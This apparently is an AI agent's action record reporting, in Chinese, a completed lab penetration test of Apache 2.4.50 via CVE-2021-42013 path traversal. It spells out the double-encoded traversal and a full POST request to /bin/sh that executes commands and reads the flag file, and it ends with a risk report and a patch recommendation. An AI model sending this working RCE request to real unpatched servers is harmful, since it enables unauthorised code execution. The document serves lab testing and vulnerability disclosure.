# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 渗透测试完成\n\n**Flag: `flag{34bf3705-7f13-4540-b94f-273371c323f1}`**\n\n### 漏洞\nApache 2.4.50 路径穿越（CVE-2021-41773 修复不完整的 CVE-2021-42013），/cgi-bin/ 为 ScriptAlias 映射，穿越出的路径按 CGI 执行 → 未授权 RCE（daemon 权限）。\n\n### 利用过程\n1. 确认 `/cgi-bin/` 映射存在（403），`/icons/` 等其他路径均不可利用（404）。\n2. 关键点：穿越段必须用双重编码 `.%%32e`（解码后为 `.%2e`，再次解码为 `..`），`.%%32e%%32e` 等变体均无效。\n3. 穿越验证：`GET /cgi-bin/.%%32e/.%%32e/.%%32e/.%%32e/bin/sh` → 500（路径已越过 cgi-bin 映射）。\n4. RCE：`POST /cgi-bin/.%%32e/.%%32e/.%%32e/.%%32e/bin/sh`，body 作为 stdin 传给 shell：\n   ```\n   POST /cgi-bin/.%%32e/.%%32e/.%%32e/.%%32e/bin/sh HTTP/1.1\n   Host: 127.0.0.1:32824\n   Content-Length: 29\n\n   echo; id; cat /FLAG.txt\n   ```\n   返回 200，`id` → `uid=1(daemon)`，`cat /FLAG.txt` → flag。\n\n### 交付物\n- 证据已沉淀（apache42013-rce-flag 等）\n- 风险已上报风险库（CRITICAL，risk_hash `d33df13e1e7f4d0c0e8c9fe60d0fbd20`）\n- 修复建议：升级 Apache ≥ 2.4.51","identifier":"deliver_flag"}
```

